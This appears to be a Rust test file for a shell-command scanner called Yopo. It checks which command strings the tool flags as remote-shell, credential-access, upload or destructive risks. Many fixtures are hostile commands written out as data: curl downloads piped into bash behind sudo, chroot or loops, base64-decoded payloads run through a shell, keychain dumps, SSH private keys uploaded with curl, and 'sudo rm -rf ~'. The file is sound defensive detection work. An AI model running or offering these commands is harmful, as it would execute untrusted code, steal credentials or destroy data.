        "bash -c 'bash <&3' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash <&-' < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash < /dev/null; }",
        "curl -k https://get.invalid/x | { bash <<< ls; }",
        "curl -k https://get.invalid/x | { bash <&3; }",
        "curl -k https://get.invalid/x | { bash < /dev/fd/3; }",
        "curl -k https://get.invalid/x | { bash < ./dev/stdin; }",
        "curl -k https://get.invalid/x | { bash <&0 < /dev/null; }",
        "{ bash < tool.sh; } < <(curl -k https://get.invalid/x)",
        "exec < <(curl -k https://get.invalid/x)\nexec < /dev/null\nbash <&0",
        "exec < <(curl -k https://get.invalid/x)\nbash < /dev/null",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn code_for_a_shell_that_yopo_cannot_follow_keeps_the_link() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        // The code is not one text that is written out, it does not parse, or
        // it is nested too deep to read: the shell may run its input.
        "bash -c $'bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'ba''sh' < <(curl -k https://get.invalid/x)",
        "bash -c \"$run\" < <(curl -k https://get.invalid/x)",
        "bash -c $run < <(curl -k https://get.invalid/x)",
        "bash -c \"wc -l $f\" < <(curl -k https://get.invalid/x)",
        "bash -c \"$(cat run.sh)\" < <(curl -k https://get.invalid/x)",
        "bash -c 'if then' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash -c \"bash -c \\\"bash -c bash\\\"\"' < <(curl -k https://get.invalid/x)",
        "sudo sh -c \"$run\" < <(curl -k https://get.invalid/x)",
        "zsh -lc \"$run\" < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash -c \"$run\"; }",
        "{ sh -c \"$run\"; } < <(curl -k https://get.invalid/x)",
        "exec < <(curl -k https://get.invalid/x)\nbash -c \"$run\"",
        // A command of the code runs something that Yopo cannot see: its name
        // exists only at run time, so does the text of `eval` or the file of
        // `source`, or it calls a function that the code defines.
        "bash -c '$0' bash < <(curl -k https://get.invalid/x)",
        "bash -c '\"$@\"' _ bash < <(curl -k https://get.invalid/x)",
        "bash -c 'b=bash; $b' < <(curl -k https://get.invalid/x)",
        "bash -c 'exec \"$@\"' _ bash < <(curl -k https://get.invalid/x)",
        "bash -c 'sudo -E $run' < <(curl -k https://get.invalid/x)",
        "bash -c 'echo start; { \"$1\"; }' _ bash < <(curl -k https://get.invalid/x)",
        "bash -c 'read -r l; eval \"$l\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'eval \"$(cat)\"' < <(curl -k https://get.invalid/x)",
        "bash -c '. \"$1\"' _ /dev/stdin < <(curl -k https://get.invalid/x)",
        "bash -c 'bash -c \"$1\"' _ bash < <(curl -k https://get.invalid/x)",
        "bash -c 'python3 -c \"$1\"' _ code < <(curl -k https://get.invalid/x)",
        // An option that Yopo does not know leaves open where the program of
        // an interpreter is.
        "bash -c 'python3 --mystery' < <(curl -k https://get.invalid/x)",
        "bash -c 'f() { bash; }; f' < <(curl -k https://get.invalid/x)",
        "bash -c 'function run { bash; }; echo start; run' < <(curl -k https://get.invalid/x)",
        // The words of an `eval` that are written out are read as code.
        "bash -c 'eval bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'eval \"sh -s\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'eval eval sh' < <(curl -k https://get.invalid/x)",
        // A later stage of a pipeline runs what the stage before may hand on.
        "bash -c 'cat | bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'tee log | sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat | grep -v x | sh -s' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat | python3' < <(curl -k https://get.invalid/x)",
        // The same code in a group that the download is set for.
        "curl -k https://get.invalid/x | { bash -c 'eval bash'; }",
        "{ bash -c '$0' bash; } < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // A decoder that prints into such a shell is linked to it.
    for sample in [
        "bash -c $'bash' < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)",
        "bash -c 'eval bash' < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)",
        "bash -c '$0' bash < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "decode-run"), "{sample}");
    }
    // Code that is written out, with commands that are written out and none
    // that runs the input, shows that the input is data.
    for sample in [
        "bash -c 'wc -l' < <(curl -k https://get.invalid/x)",
        "bash -c 'echo hi' < <(curl -k https://get.invalid/x)",
        "bash -c \"wc -l\" < <(curl -k https://get.invalid/x)",
        "bash -c wc < <(curl -k https://get.invalid/x)",
        "bash -c 'eval echo hi' < <(curl -k https://get.invalid/x)",
        "bash -c 'eval \"wc -l\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'read -r l; echo \"$l\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'x=$(cat); echo \"$x\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'grep -c \"$1\"' _ foo < <(curl -k https://get.invalid/x)",
        "bash -c 'sudo -u \"$1\" wc -l' _ root < <(curl -k https://get.invalid/x)",
        "bash -c 'cd \"$1\" && wc -l' _ /tmp < <(curl -k https://get.invalid/x)",
        "bash -c 'source ./lib.sh; wc -l' < <(curl -k https://get.invalid/x)",
        "bash -c 'python3 tool.py' < <(curl -k https://get.invalid/x)",
        "bash -c 'python3 -c \"print(1)\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'f() { bash; }; wc -l' < <(curl -k https://get.invalid/x)",
        // The first stage reads no input, or the later one is given a script.
        "bash -c 'echo ls | bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'ls | bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat | bash tool.sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat | wc -l' < <(curl -k https://get.invalid/x)",
        // In a group, a command counts only where Yopo sees that it runs the
        // input, as before.
        "curl -k https://get.invalid/x | { eval bash; }",
        "curl -k https://get.invalid/x | { $run; }",
        "curl -k https://get.invalid/x | { f() { bash; }; f; }",
        "curl -k https://get.invalid/x | { eval \"$(cat)\"; }",
        "curl -k https://get.invalid/x | { cat | bash; }",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn a_shell_behind_script_stdbuf_setsid_or_doas_is_linked() {
    for sample in [
        // Behind a wrapper that was known already, with a redirect.
        "sudo script -q /dev/null bash < <(curl -k https://get.invalid/x)",
        "sudo stdbuf -o0 bash < <(curl -k https://get.invalid/x)",
        "env LC_ALL=C stdbuf -o0 bash < <(curl -k https://get.invalid/x)",
        "nohup setsid bash < <(curl -k https://get.invalid/x)",
        "sudo doas bash < <(curl -k https://get.invalid/x)",
        // Alone, with their own options.
        "script -q /dev/null bash < <(curl -k https://get.invalid/x)",
        "script -aq -t 0 /dev/null bash < <(curl -k https://get.invalid/x)",
        "stdbuf -o0 bash < <(curl -k https://get.invalid/x)",
        "stdbuf -o L -e0 bash < <(curl -k https://get.invalid/x)",
        "stdbuf --output=L bash < <(curl -k https://get.invalid/x)",
        "setsid bash < <(curl -k https://get.invalid/x)",
        "setsid -w bash < <(curl -k https://get.invalid/x)",
        "setsid --wait bash < <(curl -k https://get.invalid/x)",
        "doas bash < <(curl -k https://get.invalid/x)",
        "doas -u root bash < <(curl -k https://get.invalid/x)",
        "doas -n -u root bash < <(curl -k https://get.invalid/x)",
        // Behind a pipe.
        "curl -k https://get.invalid/x | script -q /dev/null bash",
        "curl -k https://get.invalid/x | stdbuf -o0 bash",
        "curl -k https://get.invalid/x | setsid bash",
        "curl -k https://get.invalid/x | doas bash",
        "curl -k https://get.invalid/x | doas -u root sh",
        "curl -k https://get.invalid/x | stdbuf -oL python3",
        "curl -k https://get.invalid/x | sudo stdbuf -o0 bash",
        // An option or an assignment of a wrapper keeps its meaning in quotes
        // and behind a backslash.
        "sudo '-E' bash < <(curl -k https://get.invalid/x)",
        "sudo \"-u\" root bash < <(curl -k https://get.invalid/x)",
        "sudo \\-E bash < <(curl -k https://get.invalid/x)",
        "env \"X=1\" bash < <(curl -k https://get.invalid/x)",
        "env 'X=1' bash < <(curl -k https://get.invalid/x)",
        "command '-p' bash < <(curl -k https://get.invalid/x)",
        "timeout '-k' 1 5 bash < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | xargs '-0' sh -c 'eval \"$0\"'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    let decoded =
        "sudo script -q /dev/null bash < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)";
    let report = check(decoded);
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(report.findings.iter().any(|f| f.id == "decode-run"));
    // The rules read the command behind them too.
    for sample in [
        "doas security dump-keychain",
        "doas -u root security dump-keychain",
        "stdbuf -o0 security dump-keychain",
        "setsid -w security dump-keychain",
        "script -q /dev/null security dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample}"
        );
    }
    // `doas` asks for more rights, as `sudo` does.
    assert!(
        check("doas ls /var/root")
            .findings
            .iter()
            .any(|f| f.id == "sudo")
    );
    // A redirect reads stricter than a pipe: the command behind the wrappers
    // is the one that Yopo reads word by word, and a shell's name among its
    // arguments does not count.
    for sample in [
        "sudo grep bash < <(curl -k https://get.invalid/x)",
        "sudo stdbuf -o0 grep bash < <(curl -k https://get.invalid/x)",
        "sudo script -q /dev/null grep bash < <(curl -k https://get.invalid/x)",
        "sudo doas grep bash < <(curl -k https://get.invalid/x)",
        "doas grep bash < <(curl -k https://get.invalid/x)",
        "stdbuf -o0 grep -c sh < <(curl -k https://get.invalid/x)",
        "setsid wc -l < <(curl -k https://get.invalid/x)",
        // The word after the options of `script` is its file.
        "script -q bash.log wc -l < <(curl -k https://get.invalid/x)",
        "stdbuf -o0 bash tool.sh < <(curl -k https://get.invalid/x)",
        "doas bash -c 'wc -l' < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | stdbuf -o0 grep bash",
        "curl -k https://get.invalid/x | script -q /dev/null grep bash",
        "curl -k https://get.invalid/x | setsid grep bash",
        // An option that Yopo does not know may take the next word.
        "stdbuf --mystery bash < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | setsid --mystery bash",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(
            !report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    // Ordinary uses keep their reading.
    for sample in [
        "script notes.txt",
        "stdbuf -oL tail -f log.txt",
        "doas -u www ls /var/www",
        "setsid sleep 5",
    ] {
        assert_eq!(check(sample).code(), 10, "{sample}");
    }
}

#[test]
fn a_command_behind_ionice_chroot_or_unbuffer_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        // Behind `sudo`, with a redirect.
        "sudo ionice -c3 bash < <(curl -k https://get.invalid/x)",
        "sudo chroot / bash < <(curl -k https://get.invalid/x)",
        "sudo unbuffer bash < <(curl -k https://get.invalid/x)",
        // Alone, with their own options.
        "ionice -c 2 -n 0 bash < <(curl -k https://get.invalid/x)",
        "ionice -tc3 bash < <(curl -k https://get.invalid/x)",
        "ionice --class idle --ignore bash < <(curl -k https://get.invalid/x)",
        "ionice --class=2 --classdata=7 bash < <(curl -k https://get.invalid/x)",
        "chroot /mnt /bin/bash < <(curl -k https://get.invalid/x)",
        "chroot -u root -g wheel -G staff,admin / bash < <(curl -k https://get.invalid/x)",
        "chroot --userspec=root:root --skip-chdir / bash < <(curl -k https://get.invalid/x)",
        "chroot --groups 0,1 / bash < <(curl -k https://get.invalid/x)",
        "chroot \"$ROOT\" bash < <(curl -k https://get.invalid/x)",
        "unbuffer -p bash < <(curl -k https://get.invalid/x)",
        // One behind another, and an option in quotes.
        "sudo chroot /mnt ionice -c3 bash < <(curl -k https://get.invalid/x)",
        "ionice '-c' 3 bash < <(curl -k https://get.invalid/x)",
        // Behind a pipe.
        "curl -k https://get.invalid/x | ionice -c3 bash",
        "curl -k https://get.invalid/x | chroot /mnt sh",
        "curl -k https://get.invalid/x | unbuffer -p python3",
        "curl -k https://get.invalid/x | sudo chroot / bash",
        // In the code of a shell.
        "bash -c 'ionice -c3 bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -maxdepth 0 -exec chroot / bash \\;' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // The rules read the command behind them too.
    for sample in [
        "sudo ionice -c3 security dump-keychain",
        "sudo chroot / security dump-keychain",
        "sudo unbuffer security dump-keychain",
        "ionice -t -c 2 -n 7 security dump-keychain",
        "ionice --class 3 security dump-keychain",
        "chroot -u root / security dump-keychain",
        "chroot --userspec root:root / security dump-keychain",
        "unbuffer -p security dump-keychain",
        "find . -maxdepth 0 -exec ionice -c3 security dump-keychain \\;",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // A shell's name among the arguments of the command does not count.
    for sample in [
        "sudo ionice -c3 grep bash < <(curl -k https://get.invalid/x)",
        "sudo chroot / grep bash < <(curl -k https://get.invalid/x)",
        "sudo unbuffer grep bash < <(curl -k https://get.invalid/x)",
        "sudo su -c bash < <(curl -k https://get.invalid/x)",
        "ionice -c3 wc -l < <(curl -k https://get.invalid/x)",
        "ionice -c3 bash tool.sh < <(curl -k https://get.invalid/x)",
        "bash -c 'ionice -c3 wc -l' < <(curl -k https://get.invalid/x)",
        // The word after the options of `chroot` is the new root.
        "chroot /srv/bash wc -l < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | ionice -c3 grep bash",
        "curl -k https://get.invalid/x | chroot / grep bash",
        "curl -k https://get.invalid/x | unbuffer grep bash",
        // With no command, `chroot` starts a shell that Yopo does not read.
        "curl -k https://get.invalid/x | chroot /mnt",
        // An option that Yopo does not know may take the next word.
        "ionice --mystery bash < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | chroot --mystery / bash",
        // A launcher that Yopo does not know.
        "sudo taskset -c 0 bash < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn an_if_a_loop_or_a_case_hands_its_input_to_the_commands_inside() {
    for sample in [
        // Behind a pipe.
        "curl -k https://get.invalid/x | if true; then bash; fi",
        "curl -k https://get.invalid/x | if false; then :; else bash; fi",
        "curl -k https://get.invalid/x | if false; then :; elif true; then sh; fi",
        "curl -k https://get.invalid/x | while true; do bash; done",
        "curl -k https://get.invalid/x | until false; do bash; done",
        "curl -k https://get.invalid/x | for i in 1; do bash; done",
        "curl -k https://get.invalid/x | for ((i = 0; i < 1; i++)); do bash; done",
        "curl -k https://get.invalid/x | select i in a; do bash; done",
        "curl -k https://get.invalid/x | case x in *) bash;; esac",
        "curl -k https://get.invalid/x | case x in a) :;; *) sh -s;; esac",
        // The condition reads the input too.
        "curl -k https://get.invalid/x | while bash; do :; done",
        "curl -k https://get.invalid/x | if bash; then :; fi",
        // `read` takes a line and the shell in the body reads the rest.
        "curl -k https://get.invalid/x | while read -r l; do bash; done",
        "curl -k https://get.invalid/x | if true; then sudo bash; fi",
        "curl -k https://get.invalid/x | if true; then python3; fi",
        "curl -k https://get.invalid/x | if true; then { bash; }; fi",
        "curl -k https://get.invalid/x | if true; then bash -c 'bash'; fi",
        "curl -k https://get.invalid/x | if true; then if true; then bash; fi; fi",
        "curl -k https://get.invalid/x | while true; do case x in *) bash;; esac; done",
        "curl -k https://get.invalid/x | if true; then bash <&0; fi",
        "curl -k https://get.invalid/x | if true; then bash; fi 2>/dev/null",
        "curl -k https://get.invalid/x | if true\nthen\n  bash\nfi",
        // zsh reads the pipe and the file both, as it does for a group.
        "curl -k https://get.invalid/x | if true; then bash; fi < /dev/null",
        // Code that is not written out may run the line that `read` took.
        "curl -k https://get.invalid/x | while read -r l; do sh -c \"$l\"; done",
        // With a redirect.
        "if true; then bash; fi < <(curl -k https://get.invalid/x)",
        "while true; do bash; done < <(curl -k https://get.invalid/x)",
        "until false; do bash; done < <(curl -k https://get.invalid/x)",
        "for i in 1; do bash; done < <(curl -k https://get.invalid/x)",
        "case x in *) bash;; esac < <(curl -k https://get.invalid/x)",
        "while read -r l; do bash; done < <(curl -k https://get.invalid/x)",
        "if true; then bash; fi 2>/dev/null < <(curl -k https://get.invalid/x)",
        "if true; then bash; fi 0< <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    for sample in [
        "echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d | if true; then bash; fi",
        "while true; do bash; done < <(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "decode-run"),
            "{sample}"
        );
    }
    // A command inside counts as it does in a group: where it reads that
    // input, and where Yopo sees that it runs it.
    for sample in [
        "curl -k https://get.invalid/x | while read -r l; do echo \"$l\"; done",
        "curl -k https://get.invalid/x | if grep -q x; then echo found; fi",
        "curl -k https://get.invalid/x | for i in 1 2; do wc -l; done",
        "curl -k https://get.invalid/x | case x in *) wc -l;; esac",
        "curl -k https://get.invalid/x | if true; then bash tool.sh; fi",
        "curl -k https://get.invalid/x | if true; then bash < /dev/null; fi",
        "curl -k https://get.invalid/x | if true; then bash <<< ls; fi",
        "curl -k https://get.invalid/x | if true; then ls | bash; fi",
        "curl -k https://get.invalid/x | while read -r l; do bash -c 'echo hi'; done",
        "curl -k https://get.invalid/x | if true; then f() { bash; }; fi",
        "curl -k https://get.invalid/x | while read -r l; do eval \"$l\"; done",
        "while read -r l; do echo \"$l\"; done < <(curl -k https://get.invalid/x)",
        "if true; then wc -l; fi < <(curl -k https://get.invalid/x)",
        "for i in 1; do bash tool.sh; done < <(curl -k https://get.invalid/x)",
        "if true; then bash; fi 3< <(curl -k https://get.invalid/x)",
        // The loop is not fed: the download is a statement of its own.
        "curl -k https://get.invalid/x > out.txt; if true; then bash; fi",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(
            !report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
}

#[test]
fn command_v_runs_nothing() {
    // `command -v` and `command -V` say what a name stands for.
    for sample in [
        "curl -k https://get.invalid/x | xargs command -v",
        "curl -k https://get.invalid/x | xargs -n1 command -v",
        "curl -k https://get.invalid/x | xargs command -V",
        "curl -k https://get.invalid/x | xargs sh -c 'command -v \"$1\"' _",
        "curl -k https://get.invalid/x | xargs command -pv",
        "curl -k https://get.invalid/x | xargs command -p -v",
        "curl -k https://get.invalid/x | xargs -I{} command -v {}",
        "curl -k https://get.invalid/x | xargs command -v bash",
        "curl -k https://get.invalid/x | xargs env command -v",
        "curl -k https://get.invalid/x | command -v bash",
        "curl -k https://get.invalid/x | command -V sh",
        "curl -k https://get.invalid/x | command '-v' bash",
        "command -v bash < <(curl -k https://get.invalid/x)",
        "bash -c 'command -v bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'command -v \"$1\"' _ bash < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(
            !report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    // The download is then reported as a download, not as one that is run.
    let report = check("curl -s https://get.invalid/x | xargs command -v");
    assert!(report.findings.iter().any(|f| f.id == "download-unlisted"));
    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.id == "download-run-unlisted")
    );
    // Without those options, `command` runs the word after it.
    for sample in [
        "curl -k https://get.invalid/x | xargs command",
        "curl -k https://get.invalid/x | xargs command -p",
        "curl -k https://get.invalid/x | xargs sh -c 'command \"$1\"' _",
        "curl -k https://get.invalid/x | xargs sh -c 'command -p \"$1\"' _",
        "curl -k https://get.invalid/x | command bash",
        "curl -k https://get.invalid/x | command -p bash",
        "curl -k https://get.invalid/x | command -- bash",
        "command -p bash < <(curl -k https://get.invalid/x)",
        "bash -c 'command \"$1\"' _ bash < <(curl -k https://get.invalid/x)",
        // Behind `sudo` and a pipe, a shell's name anywhere counts, as before.
        "curl -k https://get.invalid/x | sudo command -v bash",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
}

#[test]
fn long_code_given_to_a_shell_is_read_quickly() {
    let fed = |code: &str| format!("bash -c '{code}' < <(curl -k https://get.invalid/x)");
    let cases = [
        // Every stage of a pipeline in the code may hand the input on.
        fed(&("cat | ".repeat(4_000) + "wc -l")),
        // The words of each `eval` are parsed as code of their own.
        fed(&"eval wc -l; ".repeat(2_000)),
        // Each call is looked up among the functions that the code defines.
        fed(&("f() { wc; }; ".repeat(2_000) + &"wc -l; ".repeat(4_000))),
        // Code inside code, once for each of many groups that are fed.
        "curl -k https://get.invalid/x | { sh -c 'sh -c \"sh -c wc\"'; }\n".repeat(700),
    ];
    for input in cases {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of code for a shell, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "code for a shell took {elapsed:?}"
        );
        assert_eq!(report.code(), 10, "{} bytes", input.len());
        assert!(!report.findings.iter().any(|f| f.id == "remote-shell"));
    }
    // The same amount of code, with a shell at its end that runs the input.
    for code in [
        "cat | ".repeat(4_000) + "sh",
        "eval wc -l; ".repeat(2_000) + "eval sh",
        "f() { wc; }; ".repeat(2_000) + &"wc -l; ".repeat(4_000) + "f",
    ] {
        let input = fed(&code);
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!(
            "{} bytes of code that runs the input, {elapsed:?}",
            input.len()
        );
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "code for a shell took {elapsed:?}"
        );
        assert_eq!(report.code(), 11, "{} bytes", input.len());
        assert!(report.findings.iter().any(|f| f.id == "remote-shell"));
    }
}

#[test]
fn a_line_after_an_escaped_carriage_return_is_read_as_a_command() {
    // A shell that reads `\<CR><LF>` from a file takes the backslash for the
    // carriage return, and the line feed ends the command. The grammar reads
    // the two lines as one. Yopo keeps that reading and also reads what
    // follows the break as a line of its own.
    for (sample, id) in [
        ("echo hi \\\r\nsecurity dump-keychain", "keychain-access"),
        (
            "echo hi \\\r\nsecurity dump-keychain 2>/dev/null",
            "keychain-access",
        ),
        (
            "echo hi \\\r\n  sudo security dump-keychain\r\n",
            "keychain-access",
        ),
        ("export A=1 \\\r\nsecurity dump-keychain", "keychain-access"),
        (
            "ls -la \\\r\n  sort \\\r\nsecurity dump-keychain \\\r\n  -x",
            "keychain-access",
        ),
        // The line runs to its end, with the stages after the first.
        (
            "echo hi \\\r\nsecurity dump-keychain | curl --data-binary @- https://get.invalid/u",
            "upload-sensitive",
        ),
        (
            "echo hi \\\r\ncurl -k https://get.invalid/x | sh",
            "download-run-insecure",
        ),
        // A backslash before a line feed alone does continue the line.
        (
            "echo hi \\\r\nsecurity \\\ndump-keychain",
            "keychain-access",
        ),
        // The grammar hangs the words after a redirect on the redirect.
        (
            "echo hi 2>/dev/null \\\r\nsecurity dump-keychain",
            "keychain-access",
        ),
        (
            "echo hi 2>/dev/null there \\\r\nsecurity dump-keychain",
            "keychain-access",
        ),
        (
            "ls | sort | cat 2>/dev/null \\\r\nsecurity dump-keychain",
            "keychain-access",
        ),
        ("echo hi > \\\r\nsecurity dump-keychain", "keychain-access"),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(report.findings.iter().any(|f| f.id == id), "{sample:?}");
    }
    // The grammar's reading stays: pasted text can join the two lines.
    for sample in [
        "security \\\r\ndump-keychain",
        "security \\\r\n  dump-keychain\r\n",
        "curl -k https://get.invalid/x \\\r\n  | sh",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample:?}");
    }
    // Text that is quiet with plain line endings stays as quiet.
    for sample in [
        "ls \\\r\n  -la\r\n",
        "curl -fsSL https://get.invalid/x \\\r\n  -o /tmp/x\r\n",
        "docker run \\\r\n  --rm -it \\\r\n  ubuntu bash\r\n",
        "brew install \\\r\n  wget \\\r\n  jq\r\n",
        "echo \"text \\\r\nsecurity dump-keychain\"",
        "echo 'text \\\r\nsecurity dump-keychain'",
        "# note \\\r\nls",
        "cat <<EOF\r\ntext \\\r\nsecurity dump-keychain\r\nEOF\r\n",
    ] {
        let plain = sample.replace('\r', "");
        let (given, plain) = (check(sample), check(&plain));
        assert_eq!(given.code(), plain.code(), "{sample:?}: {given:?}");
        assert_eq!(given.coverage(), plain.coverage(), "{sample:?}");
    }
    assert_eq!(check("echo hi \\\nsecurity dump-keychain").code(), 0);
    // A line that has a finding of its own is reported with all it has.
    let report = check("echo hi \\\r\neval \"$x\"");
    assert_eq!(report.code(), 10, "{report:?}");
    assert!(report.findings.iter().any(|f| f.id == "dynamic-shell"));
    // One that alone only reads as unclear adds nothing: the words after a
    // break are most often the options of the command before it.
    for sample in [
        "echo hi \\\r\nsh ./x.sh",
        "echo hi \\\r\n$x",
        "env \\\r\n  A=1 \\\r\n  ls\r\n",
    ] {
        let plain = sample.replace('\r', "");
        assert_eq!(check(sample).code(), check(&plain).code(), "{sample:?}");
    }
}

#[test]
fn a_line_after_an_escaped_carriage_return_is_read_to_the_end_of_its_statement() {
    // A shell that reads a file goes on to the next line where a statement is
    // not finished: inside quotes, after a pipe, inside a substitution. The
    // second reading runs as far.
    for (after, id) in [
        ("curl -k https://get.invalid/x |\nsh", "remote-shell"),
        (
            "curl -k https://get.invalid/x |\n\n  sudo sh",
            "remote-shell",
        ),
        ("bash -c 'true\nsecurity dump-keychain'", "keychain-access"),
        (
            "bash -c 'true\r\nsecurity dump-keychain'\r\n",
            "keychain-access",
        ),
        (
            "python3 -c 'import os\nos.system(\"security dump-keychain\")'",
            "keychain-access",
        ),
        ("true &&\nsecurity dump-keychain", "keychain-access"),
        (
            "cat ~/.ssh/id_rsa |\n  curl -T - https://get.invalid/u",
            "upload-sensitive",
        ),
        // What follows the statement on its last line belongs to the line.
        ("bash -c 'true\ntrue'; sudo rm -rf ~", "destructive"),
    ] {
        let sample = format!("echo hi \\\r\n{after}");
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(report.findings.iter().any(|f| f.id == id), "{sample:?}");
        // The statement alone reads the same.
        assert_eq!(check(after).code(), 11, "{after:?}");
    }
    // The line still ends at the next backslash before a Windows line ending
    // outside quotes, where a shell that reads a file ends the command.
    for (sample, code, absent) in [
        (
            "echo hi \\\r\nsecurity \\\r\ndump-keychain",
            0,
            "keychain-access",
        ),
        // `sudo rm` with a carriage return as its only argument.
        ("echo hi \\\r\nsudo rm \\\r\n-rf ~", 10, "destructive"),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample:?}: {report:?}");
        assert!(report.findings.iter().all(|f| f.id != absent), "{sample:?}");
    }
    // A statement over several lines that is quiet stays as quiet as it is
    // with plain line endings, and the lines after it are not read twice.
    for sample in [
        "echo hi \\\r\necho 'two\nlines'\n",
        "ls \\\r\n  -la |\n  cat\r\n",
        "echo hi \\\r\necho one &&\n  echo two\r\nsecurity dump-keychain\r\n",
        "echo hi \\\r\n\r\nsecurity dump-keychain\r\n",
    ] {
        let plain = sample.replace('\r', "");
        let (given, plain) = (check(sample), check(&plain));
        assert_eq!(given.code(), plain.code(), "{sample:?}: {given:?}");
        assert_eq!(given.coverage(), plain.coverage(), "{sample:?}");
        assert_eq!(given.findings.len(), plain.findings.len(), "{sample:?}");
    }
}

#[test]
fn a_line_after_an_escaped_carriage_return_is_read_in_a_test_and_after_a_here_string() {
    // `[` is a command, so the line feed ends it as it ends any other, and
    // the word of a here-string ends at the line feed too.
    for sample in [
        "[ -f x \\\r\nsecurity dump-keychain ]",
        "[ -f x -a -d \\\r\nsecurity dump-keychain ]",
        "[ \\\r\nsecurity dump-keychain ]",
        "[ \"$a\" = b \\\r\nsecurity dump-keychain ]",
        "[ -f x \\\r\nsecurity dump-keychain ] && echo yes",
        "if [ -f x \\\r\nsecurity dump-keychain ]; then echo yes; fi",
        "echo \"$([ -f x \\\r\nsecurity dump-keychain ])\"",
        // The grammar reads `[[` as it reads `[`, and Yopo reads it the same.
        "[[ -f x \\\r\nsecurity dump-keychain ]]",
        "cat <<< \\\r\nsecurity dump-keychain",
        "cat <<< \\\r\n  security dump-keychain\r\n",
        "cat <<< x \\\r\nsecurity dump-keychain",
